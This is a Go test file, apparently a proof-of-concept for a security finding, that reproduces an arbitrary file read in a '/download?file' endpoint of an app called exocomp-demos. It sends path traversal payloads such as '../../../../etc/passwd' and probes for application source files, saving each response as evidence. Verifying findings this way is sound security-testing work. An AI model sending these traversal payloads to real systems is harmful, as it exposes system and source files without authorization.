package poc

import (
	"strings"
	"testing"
)

// TestPathTraversalDownload reproduces fnd_c4624796 (arbitrary file read in
// the /download?file parameter). All requests are read-only.
func TestPathTraversalDownload(t *testing.T) {
	// Baseline file inside /app/files.
	base := getRaw(t, "/download", "file=welcome.txt")
	writeEvidence(t, "traversal_baseline.txt", base)
	if base.Status != 200 || !strings.Contains(base.Body, "Welcome to the exocomp-demos") {
		t.Fatalf("baseline download failed: status=%d body=%q", base.Status, base.Body)
	}

	// A literal ../ traversal sequence is honored by the handler.
	dotdot := getRaw(t, "/download", "file=../files/welcome.txt")
	writeEvidence(t, "traversal_dotdot.txt", dotdot)
	if dotdot.Status != 200 || !strings.Contains(dotdot.Body, "Welcome to the exocomp-demos") {
		t.Fatalf("../files/welcome.txt failed: status=%d body=%q", dotdot.Status, dotdot.Body)
	}

	// Escaping /app/files entirely: read /etc/passwd, a file clearly outside
	// the intended directory.
	etc := getRaw(t, "/download", "file=../../../../etc/passwd")
	writeEvidence(t, "traversal_etc_passwd.txt", etc)
	if etc.Status != 200 || !strings.Contains(etc.Body, "root:") {
		t.Fatalf("reading /etc/passwd failed: status=%d body=%q", etc.Status, etc.Body)
	}

	// Exploratory (non-asserted) read of the application source to further
	// demonstrate arbitrary file read.
	for _, candidate := range []string{"../app.py", "../main.py", "../server.py", "../app/main.py"} {
		src := getRaw(t, "/download", "file="+candidate)
		t.Logf("source candidate %s: status=%d body-prefix=%q", candidate, src.Status, prefix(src.Body, 80))
		if src.Status == 200 {
			writeEvidence(t, "traversal_app_source.txt", src)
			break
		}
	}

	t.Logf("Path traversal confirmed: /etc/passwd readable outside /app/files")
}

func prefix(s string, n int) string {
	if len(s) < n {
		return s
	}
	return s[:n]
}
